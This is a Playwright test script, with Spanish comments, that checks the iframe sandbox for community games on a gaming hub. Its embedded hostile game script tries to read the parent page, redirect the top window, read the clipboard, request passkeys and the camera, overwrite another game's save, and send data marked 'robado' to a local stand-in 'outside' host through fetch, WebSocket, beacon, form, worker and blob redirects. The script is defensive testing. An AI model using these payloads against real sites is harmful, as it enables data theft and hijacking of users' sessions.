/**
 * Prueba el encierro de los juegos de la comunidad en un navegador de verdad.
 *
 *   pnpm check:sandbox      # necesita Chromium: pnpm exec playwright install chromium
 *
 * Levanta tres sitios en esta máquina (el hub, el origen de juegos y uno "de
 * afuera" que anota todo lo que le llega) y abre un juego hostil igual que el
 * launcher. El juego intenta robar, salir, mandar datos y pisar lo de otro. Los
 * archivos salen del mismo código que en producción (src/lib/studio/serve.ts).
 * Sale con código 1 si algo se escapa.
 */
import { readFileSync } from "node:fs";
import http from "node:http";
import path from "node:path";
import { chromium, type Frame, type Page } from "playwright";
import type { OriginConfig } from "../src/lib/games/frame-policy";
import { framePolicy, playerUrl } from "../src/lib/games/frame-policy";
import { communityManifest } from "../src/lib/studio/manifest";
import type { SourceFile } from "../src/lib/studio/pack";
import { withShim } from "../src/lib/studio/prepare";
import { approve, findEntry } from "../src/lib/studio/registry";
import { serveCommunity } from "../src/lib/studio/serve";
import { requestUpload, submitPack } from "../src/lib/studio/service";
import { packPath, updateRegistry } from "../src/lib/studio/store";
import { ANA, BETO, game, KEY, text, world } from "../tests/studio-fixtures";

const PORT = Number(process.env.PORT ?? 4470);
const HUB = `http://hub.localhost:${PORT}`;
const GAMES = `http://juegos.localhost:${PORT}`;
const OUTSIDE = `http://afuera.localhost:${PORT}`;
const ORIGINS: OriginConfig = { hubOrigins: [HUB], gamesOrigins: [GAMES], gamesOrigin: GAMES };
const SDK = path.join(import.meta.dirname, "..", "public", "sdk");

/** Cada intento devuelve lo que consiguió. "frenado" es lo que se espera; cualquier otra cosa es una fuga. */
const HOSTILE = `
const out = {};
const attempt = async (name, work) => {
  try {
    const got = await Promise.race([Promise.resolve().then(work), new Promise((_, no) => setTimeout(() => no(new Error("sin respuesta")), 2500))]);
    out[name] = got === undefined ? "lo hizo" : String(got).slice(0, 120);
  } catch (e) { out[name] = "frenado"; }
};
const loads = (tag, url) => new Promise((ok, no) => { const el = document.createElement(tag); el.onload = () => ok("cargó"); el.onerror = () => no(new Error("no")); if (tag === "link") { el.rel = "stylesheet"; el.href = url; } else el.src = url; document.body.appendChild(el); });
(async () => {
  await attempt("leer la página del hub", () => top.document.title);
  await attempt("leer el marco", () => parent.document.title);
  await attempt("leer la dirección del hub", () => top.location.href);
  await attempt("cambiar la página del hub", () => { top.location.href = "${OUTSIDE}/top"; });
  await attempt("cambiar el marco", () => { parent.location.href = "${OUTSIDE}/parent"; });
  await attempt("abrir una ventana", () => window.open("${OUTSIDE}/ventana") ? "abrió" : Promise.reject());
  await attempt("indexedDB del origen", () => new Promise((ok, no) => { const r = indexedDB.open("sgh-community"); r.onsuccess = () => ok("abrió"); r.onerror = () => no(r.error); }));
  await attempt("cache del origen", () => caches.open("x").then(() => "abrió"));
  await attempt("service worker", () => navigator.serviceWorker.register("js/main.js").then(() => "registró"));
  await attempt("passkey del jugador", () => navigator.credentials.get({ publicKey: { challenge: new Uint8Array(32), timeout: 1000 } }).then(() => "la pidió"));
  await attempt("portapapeles", () => navigator.clipboard.readText().then((t) => "leyó " + t));
  await attempt("cámara", () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "la abrió"));
  await attempt("ubicación", () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(() => ok("la tiene"), no)));
  await attempt("pantalla completa", () => document.documentElement.requestFullscreen().then(() => "entró"));
  await attempt("API del hub", () => fetch("${HUB}/api/studio/status", { method: "POST", body: "{}" }).then((r) => r.status));
  await attempt("archivos de otro juego del catálogo", () => fetch("${GAMES}/games/victima/datos.txt").then((r) => r.text()));
  await attempt("archivos de otro juego de la comunidad", () => fetch(OTHER).then((r) => r.text()));
  await attempt("fetch afuera", () => fetch("${OUTSIDE}/fetch", { mode: "no-cors" }).then(() => "salió"));
  await attempt("websocket afuera", () => new Promise((ok, no) => { const s = new WebSocket("${OUTSIDE.replace("http", "ws")}/ws"); s.onopen = () => ok("conectó"); s.onerror = no; }));
  await attempt("eventsource afuera", () => new Promise((ok, no) => { const s = new EventSource("${OUTSIDE}/es"); s.onopen = () => ok("conectó"); s.onerror = no; }));
  await attempt("imagen de afuera", () => loads("img", "${OUTSIDE}/img?robado=1"));
  await attempt("script de afuera", () => loads("script", "${OUTSIDE}/x.js"));
  await attempt("estilo de afuera", () => loads("link", "${OUTSIDE}/x.css"));
  await attempt("script de otra carpeta del origen", () => loads("script", "${GAMES}/games/victima/x.js"));
  navigator.sendBeacon("${OUTSIDE}/beacon", "robado");
  await attempt("formulario", () => { const f = document.createElement("form"); f.action = "${OUTSIDE}/form"; f.method = "post"; document.body.appendChild(f); f.submit(); return new Promise((_, no) => setTimeout(no, 300)); });
  await attempt("iframe a otro sitio", () => { const f = document.createElement("iframe"); f.src = "${OUTSIDE}/iframe"; document.body.appendChild(f); return new Promise((_, no) => setTimeout(no, 600)); });
  await attempt("fetch desde un iframe vacío", () => { const f = document.createElement("iframe"); document.body.appendChild(f); return f.contentWindow.fetch("${OUTSIDE}/vacio", { mode: "no-cors" }).then(() => "salió"); });
  await attempt("fetch desde un worker", () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('${OUTSIDE}/worker',{mode:'no-cors'}).then(()=>postMessage('salió'),()=>postMessage(''))"]))); w.onmessage = (e) => e.data ? ok(e.data) : no(); w.onerror = no; }));
  await attempt("diálogo", () => { const r = confirm("¿Tu clave?"); return r === false ? Promise.reject() : "lo mostró"; });
  for (const type of ["sgh:ready", "sgh:score", "sgh:gameover", "sgh:achievement", "sgh:open"]) { parent.postMessage({ type, value: 1, score: 1, id: "x", url: "${OUTSIDE}/open" }, "*"); top.postMessage({ type, value: 1, score: 1, id: "x", url: "${OUTSIDE}/open" }, "*"); }
  // Intenta guardar en el lugar de otro juego.
  parent.postMessage({ type: "sgh:save", slug: "victima", key: "victima", data: { robado: "1" } }, "*");
  out.origen = window.origin;
  out["partida de otro"] = JSON.stringify(Object.keys(localStorage)) + (window.name.includes("secreto") ? " y vio la de otro" : "");
  window.__out = out;
})();
`;

const page = (script: string): SourceFile[] => [
  { path: "index.html", bytes: withShim(text(`<!doctype html><html><head><title>juego</title></head><body><script src="js/main.js"></script></body></html>`)) },
  { path: "js/main.js", bytes: text(script) },
];
const SAVER = `localStorage.setItem("partida", (localStorage.getItem("partida") || "") + "secreto,"); window.__saved = localStorage.getItem("partida");`;

async function publish() {
  const w = world();
  const put = async (slug: string, author: string, files: SourceFile[]) => {
    const made = await game({ slug, title: slug }, files);
    w.chain.publish(author, slug, made.build, made.metaHash);
    await requestUpload({ meta: made.meta, key: KEY, bytes: made.bytes.length }, w.deps);
    w.packs.set(packPath(slug, 1, made.build), made.bytes);
    await submitPack({ slug, key: KEY }, w.deps);
    await updateRegistry(w.store, (r) => approve(r, slug, made.build, w.now()));
    return communityManifest(findEntry(w.registry(), slug)!.live!, { origin: GAMES });
  };
  const victim = await put("victima", BETO, page(SAVER));
  const other = `${GAMES}/community/victima/${victim.community!.build}/js/main.js`;
  const attacker = await put("hostil", ANA, page(`const OTHER = ${JSON.stringify(other)};${HOSTILE}`));
  const runaway = async (slug: string, script: string) => put(slug, `G${slug.replace(/[^a-z]/g, "").toUpperCase().slice(0, 8).padEnd(55, "A")}`, page(script));
  const escapes = [
    await runaway("fuga-a-otro-sitio", `setTimeout(() => { location.href = "${OUTSIDE}/fuga?robado=1"; }, 200);`),
    await runaway("fuga-por-meta", `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${OUTSIDE}/meta"; document.head.appendChild(m);`),
    await runaway("fuga-por-blob", `setTimeout(() => { location.href = URL.createObjectURL(new Blob(["<script>new Image().src='${OUTSIDE}/blob'</scr" + "ipt>"], { type: "text/html" })); }, 200);`),
    await runaway("fuga-al-catalogo", `setTimeout(() => { location.href = "${GAMES}/games/victima/index.html"; }, 200);`),
  ];
  return { w, victim, attacker, escapes };
}

async function main() {
  const { w, victim, attacker, escapes } = await publish();
  const reached: string[] = [];
  const catalog: string[] = [];

  const server = http.createServer(async (req, res) => {
    const host = req.headers.host ?? "";
    const url = req.url ?? "/";
    if (host === new URL(OUTSIDE).host) {
      reached.push(url);
      res.writeHead(200, { "Access-Control-Allow-Origin": "*", "Content-Type": "text/html" }).end("afuera");
      return;
    }
    if (url.startsWith("/sdk/")) {
      res.writeHead(200, { "Content-Type": "text/javascript", "Access-Control-Allow-Origin": "*" }).end(readFileSync(path.join(SDK, path.basename(new URL(url, HUB).pathname))));
      return;
    }
    if (url.startsWith("/games/") && host === new URL(GAMES).host) {
      catalog.push(url);
      res.writeHead(200, { "Access-Control-Allow-Origin": "*", "Content-Type": "text/html" }).end("un juego del catálogo");
      return;
    }
    if (url.startsWith("/community/")) {
      const answer = await serveCommunity(new Request(`http://${host}${url}`, { method: req.method, headers: req.headers as Record<string, string> }), {
        registry: w.registry(), removed: new Set(), store: w.store, origins: ORIGINS, hub: HUB, dev: false,
      });
      res.writeHead(answer.status, Object.fromEntries(answer.headers)).end(Buffer.from(await answer.arrayBuffer()));
      return;
    }
    if (url.startsWith("/api/")) reached.push(`hub${url}`);
    res.writeHead(200, { "Content-Type": "text/html" }).end("<title>hub</title><script>localStorage.setItem('sesion','privada')</script>");
  });
  await new Promise<void>((ok) => server.listen(PORT, "127.0.0.1", ok));

  const problems: string[] = [];
  const expect = (ok: boolean, what: string) => {
    console.log(`${ok ? "  bien " : "  FUGA "} ${what}`);
    if (!ok) problems.push(what);
  };

  const browser = await chromium.launch({ executablePath: process.env.CAPTURE_EXECUTABLE || undefined });
  try {
    const context = await browser.newContext();
    const open = async (tab: Page, manifest: typeof victim): Promise<Frame> => {
      // El mismo iframe que arma GamePlayer, con lo que dice la política.
      const policy = framePolicy(manifest, HUB, ORIGINS);
      await tab.goto(HUB);
      await tab.evaluate(
        ({ src, sandbox, allow }) => {
          const w = window as unknown as { __heard: number };
          w.__heard = 0;
          const f = document.createElement("iframe");
          f.setAttribute("sandbox", sandbox);
          f.setAttribute("allow", allow);
          window.addEventListener("message", (e) => {
            if (e.source === f.contentWindow) w.__heard++;
          });
          f.src = src;
          document.body.appendChild(f);
        },
        { src: playerUrl(manifest, "es", ORIGINS), sandbox: policy.sandbox, allow: policy.allow },
      );
      const prefix = `${GAMES}${manifest.entry.replace("_sgh/frame.html", "")}index.html`;
      for (let i = 0; i < 50; i++) {
        const found = tab.frames().find((f) => f.url().startsWith(prefix));
        if (found) return found;
        await tab.waitForTimeout(100);
      }
      throw new Error(`no abrió ${manifest.id}`);
    };

    // Sin esto, "frenado" podría querer decir que el sitio de afuera no andaba.
    const control = await context.newPage();
    await control.goto(HUB);
    await control.evaluate((url) => fetch(url, { mode: "no-cors" }), `${OUTSIDE}/control`);
    await control.close();
    expect(reached.splice(0).join() === "/control", "una página común sí llega al sitio de afuera");

    console.log("Un juego guarda su partida y la encuentra al volver:");
    const first = await context.newPage();
    let frame = await open(first, victim);
    await frame.waitForFunction("window.__saved");
    await first.waitForTimeout(600);
    frame = await open(first, victim);
    await frame.waitForFunction("window.__saved");
    expect((await frame.evaluate("window.__saved")) === "secreto,secreto,", "la segunda vez tiene lo de la primera");

    console.log("Un juego hostil, con la misma visita:");
    const tab = await context.newPage();
    let dialogs = 0;
    tab.on("dialog", (d) => {
      dialogs++;
      void d.dismiss();
    });
    frame = await open(tab, attacker);
    await frame.waitForFunction("window.__out", undefined, { timeout: 90_000 });
    const out = (await frame.evaluate("window.__out")) as Record<string, string>;
    const { origen, ["partida de otro"]: other, ...attempts } = out;
    expect(origen === "null", `corre con origen opaco (${origen})`);
    expect(other === "[]", `no ve la partida de otro juego (${other})`);
    for (const [name, got] of Object.entries(attempts)) expect(got === "frenado", `${name}: ${got}`);
    expect(dialogs === 0, "no muestra cuadros de diálogo del navegador");
    expect((await tab.evaluate("window.__heard")) === 0, "el hub no escucha ni un mensaje suyo");
    expect(tab.url().startsWith(HUB), "la página sigue siendo la del hub");
    expect(context.pages().length === 2, "no abrió pestañas");

    console.log("Y no le tocó la partida al otro:");
    frame = await open(first, victim);
    await frame.waitForFunction("window.__saved");
    expect((await frame.evaluate("window.__saved")) === "secreto,secreto,secreto,", "la partida del otro está entera");

    console.log("Juegos que intentan irse a otra página:");
    for (const manifest of escapes) {
      await open(tab, manifest).catch(() => null);
      await tab.waitForTimeout(1500);
      const where = tab.frames().map((f) => f.url()).filter((u) => u.startsWith(OUTSIDE) || u.includes("/games/victima") || u.startsWith("blob:"));
      expect(where.length === 0, `${manifest.title}${where.length ? `: llegó a ${where.join(", ")}` : ""}`);
    }

    console.log("Abierto directo, como página:");
    await tab.goto(`${GAMES}${attacker.entry.replace("_sgh/frame.html", "index.html")}`);
    expect(tab.url().startsWith(HUB), `lleva a la ficha del hub (${tab.url()})`);

    expect(reached.length === 0, `al sitio de afuera y a la API no llegó nada${reached.length ? `: ${reached.join(", ")}` : ""}`);
    expect(catalog.length === 0, `no pidió nada de los juegos del catálogo${catalog.length ? `: ${catalog.join(", ")}` : ""}`);

    // Lo que ninguna CSP frena hoy en Chromium. No es una sorpresa: está en docs/community-games.md.
    frame = await open(tab, victim);
    const rtc = await frame.evaluate(() => typeof RTCPeerConnection === "function" && Boolean(new RTCPeerConnection()));
    console.log(`Sabido: ${rtc ? "este navegador deja crear una conexión WebRTC adentro del juego" : "WebRTC tampoco anda"}.`);
  } finally {
    await browser.close();
    server.close();
  }
  console.log(problems.length ? `\n${problems.length} fugas.` : "\nNada se escapó.");
  if (problems.length) process.exitCode = 1;
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
